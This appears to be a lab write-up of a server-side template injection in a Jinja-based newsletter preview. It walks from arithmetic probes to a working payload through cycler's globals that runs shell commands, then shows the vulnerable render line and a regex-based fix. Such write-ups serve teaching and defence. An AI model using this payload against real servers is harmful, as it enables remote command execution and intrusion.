---json
{
  "repo": "bounty",
  "slug": "template-injection-preview",
  "title": "A newsletter preview that could do maths",
  "summary": "The preview filled in a customer's name. It also worked out seven times seven, and from there it was one line to a shell command.",
  "tags": ["rce", "ssti", "web"],
  "facts": [
    { "label": "Weakness", "value": "CWE-1336, template injection" },
    { "label": "Endpoint", "value": "POST /v1/preview" },
    { "label": "Impact", "value": "Commands on the server, as www-data" },
    { "label": "Tested on", "value": "Python 3.13 and Jinja 3.1.6 in a container" },
    { "label": "Target", "value": "None. This is a lab, not a program" }
  ],
  "clearance": "technique",
  "status": "published",
  "publishedOn": "2026-12-24"
}
---
## The feature

You write a newsletter, put `{{ name }}` where the customer's name should go, and press Preview. `Hi {{ name }}` comes back as `Hi Sana`.

Something on the server reads those braces. The question is how much it understands.

## Three small questions

| I send | I get | What it tells me |
| --- | --- | --- |
| `Hi {{ name }}` | `Hi Sana` | Names are filled in |
| `{{ 7*7 }}` | `49` | This isn't a search and replace. It is a language |
| `{{ 7*'7' }}` | `7777777` | Python, and most likely Jinja. Twig, its PHP cousin, says `49` here |

Nothing so far does any harm, and the third answer already tells me which manual to open.

## From a sum to a shell

Every Jinja template comes with a few helpers. One is called `cycler`, and like any Python object it can lead you back to the file it was written in:

```python title="What I put in the text field"
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

- `cycler` is always there, so I don't have to guess a name.
- `.__init__.__globals__` is everything the file behind it has imported.
- That file imports `os`, and `os` can start programs.

![Burp Repeater. The text field holds a template that starts at cycler and ends in the command id. The preview in the answer is uid=33(www-data).](/shots/ssti-preview.webp#1800x1102 "The preview is now the output of a command on the server.")

## The broken line

```python title="app.py"
return Environment().from_string(text).render(**CUSTOMER)      # the visitor writes the program
```

`render(name=...)` is safe for *values*. A customer called `{{ 7*7 }}` would do no harm. But here the visitor's text isn't the value, it is the template, and a template is a small program.

## How to fix it

This tool only ever needed two words:

```python title="The fixed route"
return re.sub(r"\{\{ *(name|city) *\}\}", lambda m: CUSTOMER[m[1]], text)
```

The same questions again, as the control: `Hi {{ name }}, {{ 7*7 }}` comes back as `Hi Sana, {{ 7*7 }}`.

If your customers need loops and conditions, pick a template language that can't reach code, such as Mustache or Liquid. Jinja's own sandbox is a second wall, not the only one: ways out of it were fixed in 3.1.5 ([CVE-2024-56326](https://nvd.nist.gov/vuln/detail/CVE-2024-56326)) and again in 3.1.6 ([CVE-2025-27516](https://nvd.nist.gov/vuln/detail/CVE-2025-27516)).

## Where I look for this

- Email and message templates, invoice layouts, report titles, "customise this page".
- Any field where the help text shows you braces.
- Error pages that repeat the address or the search word, if the page is built from a string.
